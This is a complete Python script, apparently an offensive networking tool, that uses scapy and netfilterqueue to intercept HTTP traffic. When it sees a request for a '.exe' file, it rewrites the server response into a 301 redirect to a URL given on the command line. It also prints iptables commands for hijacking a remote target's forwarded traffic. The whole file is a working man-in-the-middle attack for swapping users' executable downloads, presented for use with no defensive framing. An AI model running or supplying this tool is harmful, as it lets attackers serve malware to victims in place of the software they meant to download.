#!/usr/bin/env python3

import argparse
import scapy.all as scapy
import netfilterqueue

ack_list = []


def get_arguments():
    parser = argparse.ArgumentParser(description="Replace HTTP file downloads with a redirect to a custom URL")
    parser.add_argument("-u", "--url", dest="redirect_url", required=True, help="Replacement file URL")
    return parser.parse_args()


def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())
    if scapy_packet.haslayer(scapy.Raw):
        load = scapy_packet[scapy.Raw].load

        if scapy_packet[scapy.TCP].dport == 80:
            if b".exe" in load:
                print("[+] EXE request detected")
                ack_list.append(scapy_packet[scapy.TCP].ack)

        elif scapy_packet[scapy.TCP].sport == 80:
            if scapy_packet[scapy.TCP].seq in ack_list:
                ack_list.remove(scapy_packet[scapy.TCP].seq)
                print(f"[+] Replacing download with {REDIRECT_URL}")
                scapy_packet[scapy.Raw].load = (
                    f"HTTP/1.1 301 Moved Permanently\r\nLocation: {REDIRECT_URL}\r\n\r\n"
                ).encode()

                del scapy_packet[scapy.IP].len
                del scapy_packet[scapy.IP].chksum
                del scapy_packet[scapy.TCP].len
                del scapy_packet[scapy.TCP].chksum
                packet.set_payload(bytes(scapy_packet))

    packet.accept()


if __name__ == "__main__":
    options = get_arguments()
    REDIRECT_URL = options.redirect_url

    print(f"[+] Replacing EXE downloads with: {REDIRECT_URL}")
    print("[*] Run: iptables -I FORWARD -j NFQUEUE --queue-num 0  (for remote target)")
    print("[*] Run: iptables -I OUTPUT -j NFQUEUE --queue-num 0   (for local machine)\n")

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0, process_packet)
    queue.run()
